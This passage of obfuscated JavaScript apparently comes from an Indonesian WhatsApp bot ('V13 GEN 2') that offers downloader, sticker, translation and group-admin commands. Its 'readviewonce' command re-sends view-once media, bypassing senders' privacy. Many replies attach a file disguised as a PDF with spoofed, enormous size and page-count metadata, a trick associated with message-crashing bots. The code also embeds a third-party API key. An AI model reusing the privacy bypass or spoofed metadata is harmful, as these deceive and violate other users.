            _0x3023cb = _0x3023cb.replace(/.git$/, '');
            let _0xa416e1 = "https://api.github.com/repos/" + _0x39713f + '/' + _0x3023cb + "/zipball";
            let _0x10be1e = (await fetch(_0xa416e1, {
              'method': "HEAD"
            })).headers.get("content-disposition").match(/attachment; filename=(.*)/)[0x1];
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'document': {
                'url': _0xa416e1
              },
              'mimetype': "application/zip",
              'fileName': '' + _0x10be1e
            }, {
              'quoted': _0x160d38
            });
          } catch (_0x40acda) {
            await _0x160d38.reply("Error! repositori tidak ditemukan");
          }
        }
        break;
      case 'tt':
      case "tiktok":
        {
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "url" + "\n");
          }
          if (!_0x316a70.startsWith('https://')) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + 'url' + "\n");
          }
          await tiktokDl(q).then(async _0x4ec62a => {
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'react': {
                'text': '🕖',
                'key': _0x160d38.key
              }
            });
            if (!_0x4ec62a.status) {
              return _0x160d38.reply('Error');
            }
            if (_0x4ec62a.durations == 0x0 && _0x4ec62a.duration == "0 Seconds") {
              let _0x57ebe5 = new Array();
              let _0xd2005b = 0x0;
              for (let _0x1e7994 of _0x4ec62a.data) {
                let _0x3081fb = await prepareWAMessageMedia({
                  'image': {
                    'url': '' + _0x1e7994.url
                  }
                }, {
                  'upload': _0x5e8bb6.waUploadToServer
                });
                await _0x57ebe5.push({
                  'header': proto.Message.InteractiveMessage.Header.fromObject({
                    'title': "Foto Slide Ke *" + (_0xd2005b += 0x1) + '*',
                    'hasMediaAttachment': true,
                    ..._0x3081fb
                  }),
                  'nativeFlowMessage': proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                    'buttons': [{
                      'name': "cta_url",
                      'buttonParamsJson': "{\"display_text\":\"Link Tautan Foto\",\"url\":\"" + _0x1e7994.url + "\",\"merchant_url\":\"https://www.google.com\"}"
                    }]
                  })
                });
              }
              const _0x4b3bbe = await generateWAMessageFromContent(_0x160d38.chat, {
                'viewOnceMessageV2Extension': {
                  'message': {
                    'messageContextInfo': {
                      'deviceListMetadata': {},
                      'deviceListMetadataVersion': 0x2
                    },
                    'interactiveMessage': proto.Message.InteractiveMessage.fromObject({
                      'body': proto.Message.InteractiveMessage.Body.fromObject({
                        'text': "*Sukses*"
                      }),
                      'carouselMessage': proto.Message.InteractiveMessage.CarouselMessage.fromObject({
                        'cards': _0x57ebe5
                      })
                    })
                  }
                }
              }, {
                'userJid': _0x160d38.sender,
                'quoted': _0x160d38
              });
              await _0x5e8bb6.relayMessage(_0x160d38.chat, _0x4b3bbe.message, {
                'messageId': _0x4b3bbe.key.id
              });
            } else {
              let _0x4a6abd = await _0x4ec62a.data.find(_0x5d2ac => _0x5d2ac.type == 'nowatermark_hd' || _0x5d2ac.type == "nowatermark");
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'video': {
                  'url': _0x4a6abd.url
                },
                'mimetype': 'video/mp4',
                'caption': '*Sukses*'
              }, {
                'quoted': _0x160d38
              });
            }
          })["catch"](_0x170299 => console.log(_0x170299));
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '',
              'key': _0x160d38.key
            }
          });
        }
        break;
      case 'ssweb':
        {
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "https://example.com" + "\n");
          }
          if (!_0x573cac(_0x316a70)) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "https://example.com" + "\n");
          }
          const {
            screenshotV1: _0x3d1c20,
            screenshotV2: _0xda508b,
            screenshotV3: _0x149995
          } = require("getscreenshot.js");
          var _0x31b946 = await _0xda508b(_0x316a70);
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'image': _0x31b946,
            'mimetype': "image/png"
          }, {
            'quoted': _0x160d38
          });
        }
        break;
      case 'shortlink':
      case "shorturl":
        {
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "https://example.com" + "\n");
          }
          if (!_0x573cac(_0x316a70)) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "https://example.com" + "\n");
          }
          var _0x47e657 = await axios.get('https://tinyurl.com/api-create.php?url=' + encodeURIComponent(_0x316a70));
          var _0x4ac447 = "\n* *Shortlink by tinyurl.com*\n" + _0x47e657.data.toString() + "\n";
          return _0x160d38.reply(_0x4ac447);
        }
        break;
      case "shortlink-dl":
        {
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "https://example.com" + "\n");
          }
          if (!_0x573cac(_0x316a70)) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "https://example.com" + "\n");
          }
          var _0x5dd3bc = await fetch('https://moneyblink.com/st/?api=524de9dbd18357810a9e6b76810ace32d81a7d5f&url=' + _0x316a70);
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x5dd3bc.url
          }, {
            'quoted': _0x160d38
          });
        }
        break;
      case "idgc":
      case 'cekidgc':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync("./package.json"),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': 'PHOTO',
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          _0x160d38.reply(_0x160d38.chat);
        }
        break;
      case 'listgc':
      case 'listgrup':
        {
          if (!_0x19b9ff) {
            return;
          }
          let _0x34d560 = "\n *List all group chat*\n";
          let _0x2eb7e4 = await _0x5e8bb6.groupFetchAllParticipating();
          let _0x3deee5 = Object.values(_0x2eb7e4);
          _0x34d560 += "\n* *Total group :* " + _0x3deee5.length + "\n";
          for (const _0x3497ac of _0x3deee5) {
            _0x34d560 += "\n* *ID :* " + _0x3497ac.id + "\n* *Nama :* " + _0x3497ac.subject + "\n* *Member :* " + _0x3497ac.participants.length + "\n* *Status :* " + (_0x3497ac.announce == false ? "Terbuka" : "Hanya Admin") + "\n* *Pembuat :* " + (_0x3497ac?.["subjectOwner"] ? _0x3497ac?.['subjectOwner']['split']('@')[0x0] : "Sudah Keluar") + "\n";
          }
          return _0x160d38.reply(_0x34d560);
        }
        break;
      case 'cekidch':
      case "idch":
        {
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + 'linkchnya' + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70.includes("https://whatsapp.com/channel/")) {
            return _0x160d38.reply("Link tautan tidak valid");
          }
          let _0x5cd8f6 = _0x316a70.split("https://whatsapp.com/channel/")[0x1];
          let _0x4df012 = await _0x5e8bb6.newsletterMetadata('invite', _0x5cd8f6);
          let _0x4edf27 = "\n* *ID :* " + _0x4df012.id + "\n* *Nama :* " + _0x4df012.name + "\n* *Total Pengikut :* " + _0x4df012.subscribers + "\n* *Status :* " + _0x4df012.state + "\n* *Verified :* " + (_0x4df012.verification == "VERIFIED" ? "Terverifikasi" : "Tidak") + "\n";
          return _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x4edf27,
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "pin":
      case "pinterest":
        {
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "One Piece" + "\n");
          }
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '🔎',
              'key': _0x160d38.key
            }
          });
          let _0x4cd4b6 = await pinterest2(_0x316a70);
          if (_0x4cd4b6.length > 0xa) {
            await _0x4cd4b6.splice(0x0, 0xb);
          }
          let _0x280f05 = new Array();
          for (let _0x1317fd of _0x4cd4b6) {
            let _0x334bc1 = await prepareWAMessageMedia({
              'image': {
                'url': '' + _0x1317fd.images_url
              }
            }, {
              'upload': _0x5e8bb6.waUploadToServer
            });
            await _0x280f05.push({
              'header': proto.Message.InteractiveMessage.Header.fromObject({
                'hasMediaAttachment': true,
                ..._0x334bc1
              }),
              'nativeFlowMessage': proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                'buttons': [{
                  'name': "cta_url",
                  'buttonParamsJson': "{\"display_text\":\"Link Tautan Foto\",\"url\":\"" + _0x1317fd.images_url + "\",\"merchant_url\":\"https://www.google.com\"}"
                }]
              })
            });
          }
          const _0x2b2b3b = await generateWAMessageFromContent(_0x160d38.chat, {
            'viewOnceMessageV2Extension': {
              'message': {
                'messageContextInfo': {
                  'deviceListMetadata': {},
                  'deviceListMetadataVersion': 0x2
                },
                'interactiveMessage': proto.Message.InteractiveMessage.fromObject({
                  'body': proto.Message.InteractiveMessage.Body.fromObject({
                    'text': "\nBerikut adalah foto hasil pencarian dari *pinterest*"
                  }),
                  'carouselMessage': proto.Message.InteractiveMessage.CarouselMessage.fromObject({
                    'cards': _0x280f05
                  })
                })
              }
            }
          }, {
            'userJid': _0x160d38.sender,
            'quoted': _0x160d38
          });
          await _0x5e8bb6.relayMessage(_0x160d38.chat, _0x2b2b3b.message, {
            'messageId': _0x2b2b3b.key.id
          });
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '',
              'key': _0x160d38.key
            }
          });
        }
        break;
      case 'ai':
      case "gpt":
      case "openai":
        {
          let _0x555eb2 = _0x316a70 ? _0x316a70 : "hai";
          await _0xbee971("https://api.skyzopedia.us.kg/api/ai/openai-prompt?prompt=Sekarang Kamu Adalah Nika-Ai dan selalu gunakan bahasa Indonesia saat menjawab semua pertanyaan&msg=" + _0x555eb2).then(async _0x34a006 => {
            await _0x160d38.reply(_0x34a006.result);
          })["catch"](_0x1c99cf => _0x160d38.reply(_0x1c99cf.toString()));
        }
        break;
      case 'brat':
        {
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Cara Penggunaan:\n" + (_0x22efe9 + _0x585090) + " Depay ganteng",
              'contextInfo': {
                'document': fs.readFileSync("./package.json"),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': 'PHOTO',
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          try {
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'react': {
                'text': '⏳',
                'key': _0x160d38.key
              }
            });
            const _0x16735f = "https://api.siputzx.my.id/api/m/brat?text=" + encodeURIComponent(_0x316a70) + "&isVideo=false";
            const _0x4c6990 = await axios.get(_0x16735f, {
              'responseType': "arraybuffer"
            });
            const _0x4ea3ee = new Sticker(_0x4c6990.data, {
              'pack': "Stiker By",
              'author': 'Depayy',
              'type': "image/png"
            });
            const _0x106292 = await _0x4ea3ee.toBuffer();
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'sticker': _0x106292
            }, {
              'quoted': _0x160d38
            });
          } catch (_0x259103) {
            console.error("Error:", _0x259103);
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Maaf, terjadi kesalahan saat mencoba membuat stiker brat. Coba lagi nanti."
            }, {
              'quoted': _0x160d38
            });
          }
        }
        break;
      case "bratvid":
        {
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Cara Penggunaan:\n" + (_0x22efe9 + _0x585090) + " Depay ganteng",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          try {
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'react': {
                'text': '⏳',
                'key': _0x160d38.key
              }
            });
            const _0xec3bf6 = "https://api.siputzx.my.id/api/m/brat?text=" + encodeURIComponent(_0x316a70) + '&isVideo=true';
            const _0x374194 = await axios.get(_0xec3bf6, {
              'responseType': "arraybuffer"
            });
            const _0x58d783 = new Sticker(_0x374194.data, {
              'pack': "Stiker By",
              'author': 'Depayy',
              'type': "image/png"
            });
            const _0xebbf1c = await _0x58d783.toBuffer();
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'sticker': _0xebbf1c
            }, {
              'quoted': _0x160d38
            });
          } catch (_0x9fbed5) {
            console.error("Error:", _0x9fbed5);
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Maaf, terjadi kesalahan saat mencoba membuat stiker brat. Coba lagi nanti."
            }, {
              'quoted': _0x160d38
            });
          }
        }
        break;
      case 'qc':
        {
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "teksnya" + "\n");
          }
          var _0x4acbee;
          try {
            _0x4acbee = await _0x5e8bb6.profilePictureUrl(_0x160d38.sender, "image");
          } catch (_0x3e6982) {
            _0x4acbee = "https://telegra.ph/file/a059a6a734ed202c879d3.jpg";
          }
        }
        break;
      case "rvo":
      case "readviewonce":
        {
          if (!_0x160d38.quoted) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "dengan reply pesannya" + "\n");
          }
          let _0x15f86b = _0x160d38.quoted.message;
          let _0x9da936 = Object.keys(_0x15f86b)[0x0];
          if (!_0x15f86b[_0x9da936].viewOnce) {
            return _0x160d38.reply("Pesan itu bukan viewonce!");
          }
          let _0x506435 = await downloadContentFromMessage(_0x15f86b[_0x9da936], _0x9da936 == "imageMessage" ? "image" : _0x9da936 == "videoMessage" ? "video" : "audio");
          let _0x3325e2 = Buffer.from([]);
          for await (const _0x53593d of _0x506435) {
            _0x3325e2 = Buffer.concat([_0x3325e2, _0x53593d]);
          }
          if (/video/.test(_0x9da936)) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'video': _0x3325e2,
              'caption': _0x15f86b[_0x9da936].caption || ''
            }, {
              'quoted': _0x160d38
            });
          } else {
            if (/image/.test(_0x9da936)) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'image': _0x3325e2,
                'caption': _0x15f86b[_0x9da936].caption || ''
              }, {
                'quoted': _0x160d38
              });
            } else {
              if (/audio/.test(_0x9da936)) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'audio': _0x3325e2,
                  'mimetype': 'audio/mpeg',
                  'ptt': true
                }, {
                  'quoted': _0x160d38
                });
              }
            }
          }
        }
        break;
      case "tourl":
        {
          if (!/image/.test(_0x57d42c)) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "dengan kirim/reply foto" + "\n");
          }
          let _0xf8fa3e = await _0x5e8bb6.downloadAndSaveMediaMessage(_0x500b0c);
          const {
            ImageUploadService: _0x1430eb
          } = require("node-upload-images");
          const _0x385a2b = new _0x1430eb("pixhost.to");
          let {
            directLink: _0x406c74
          } = await _0x385a2b.uploadFromBinary(fs.readFileSync(_0xf8fa3e), "depayyy.png");
          let _0x1a8526 = _0x406c74.toString();
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x1a8526
          }, {
            'quoted': _0x160d38
          });
          await fs.unlinkSync(_0xf8fa3e);
        }
        break;
      case "tourl2":
        {
          if (!/image/.test(_0x57d42c)) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "dengan kirim/reply foto" + "\n");
          }
          let _0x16b8af = await _0x5e8bb6.downloadAndSaveMediaMessage(_0x500b0c);
          const {
            ImageUploadService: _0x2f8c8d
          } = require('node-upload-images');
          const _0x3db866 = new _0x2f8c8d('postimages.org');
          let {
            directLink: _0x32ee25
          } = await _0x3db866.uploadFromBinary(fs.readFileSync(_0x16b8af), "depayyy.png");
          let _0x11980c = _0x32ee25.toString();
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x11980c
          }, {
            'quoted': _0x160d38
          });
          await fs.unlinkSync(_0x16b8af);
        }
        break;
      case 'tr':
      case 'translate':
        {
          let _0x26943e;
          let _0x38e363;
          if (_0x316a70 || _0x160d38.quoted) {
            let _0x4888e3 = require("translate-google-api");
            if (_0x316a70 && !_0x160d38.quoted) {
              if (_0x253028.length < 0x2) {
                return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "id good night" + "\n");
              }
              _0x26943e = _0x253028[0x0];
              _0x38e363 = _0x316a70.split(" ").slice(0x1).join(" ");
            } else {
              if (_0x160d38.quoted) {
                if (!_0x316a70) {
                  return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "id good night" + "\n");
                }
                if (_0x253028.length < 0x1) {
                  return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "id good night" + "\n");
                }
                if (!_0x160d38.quoted.text) {
                  return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "id good night" + "\n");
                }
                _0x26943e = _0x253028[0x0];
                _0x38e363 = _0x160d38.quoted.text;
              }
            }
            let _0x4b789b;
            try {
              _0x4b789b = await _0x4888e3('' + _0x38e363, {
                'to': _0x26943e
              });
            } catch (_0x5288a5) {
              _0x4b789b = await _0x4888e3('' + _0x38e363, {
                'to': 'en'
              });
            } finally {
              _0x160d38.reply(_0x4b789b[0x0]);
            }
          } else {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "id good night" + "\n");
          }
        }
        break;
      case 'hd':
        {
          if (!_0xf3722f) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Balas gambar dengan caption " + (_0x22efe9 + _0x585090),
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!/image/.test(_0x57d42c)) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "dengan kirim/reply foto" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '🕖',
              'key': _0x160d38.key
            }
          });
          try {
            const {
              remini: _0x239f8d
            } = require("./library/hd.js");
            let _0x4d7dbb = await _0xf3722f.download();
            let _0x59270f = await _0x239f8d(_0x4d7dbb, 'enhance');
            _0x59270f = await _0x239f8d(_0x59270f, "enhance");
            _0x59270f = await _0x239f8d(_0x59270f, "enhance");
            _0x5e8bb6.sendFile(_0x160d38.chat, _0x59270f, '', "_Sukses Membuat HD 3x Enhance✅_", _0x160d38);
          } catch (_0x1697af) {
            console.error(_0x1697af);
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'react': {
                'text': '❌',
                'key': _0x160d38.key
              }
            });
          }
        }
        break;
      case 'add':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff && !_0x160d38.isAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.admin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x160d38.isBotAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.botAdmin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (_0x316a70) {
            const _0x486d47 = _0x316a70 ? _0x316a70.replace(/[^0-9]/g, '') + '@s.whatsapp.net' : false;
            var _0x4c4fb0 = await _0x5e8bb6.onWhatsApp(_0x486d47.split('@')[0x0]);
            if (_0x4c4fb0.length < 0x1) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Nomor tidak terdaftar di whatsapp",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            const _0x301b28 = await _0x5e8bb6.groupParticipantsUpdate(_0x160d38.chat, [_0x486d47], "add");
            return Object.keys(_0x301b28).length == 0x0 ? _0x160d38.reply("Berhasil Menambahkan " + _0x486d47.split('@')[0x0] + " Kedalam Grup Ini") : _0x160d38.reply(JSON.stringify(_0x301b28, null, 0x2));
          } else {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "62838###" + "\n");
          }
        }
        break;
      case "kick":
      case "kik":
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff && !_0x160d38.isAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.admin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x160d38.isBotAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.botAdmin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (_0x316a70 || _0x160d38.quoted) {
            const _0x1f885a = _0x160d38.mentionedJid[0x0] ? _0x160d38.mentionedJid[0x0] : _0x160d38.quoted ? _0x160d38.quoted.sender : _0x316a70 ? _0x316a70.replace(/[^0-9]/g, '') + '@s.whatsapp.net' : false;
            var _0x4c4fb0 = await _0x5e8bb6.onWhatsApp(_0x1f885a.split('@')[0x0]);
            if (_0x4c4fb0.length < 0x1) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Nomor tidak terdaftar di whatsapp",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Berhasil mengeluarkan " + _0x1f885a.split('@')[0x0] + " dari grup ini",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "@tag/reply" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
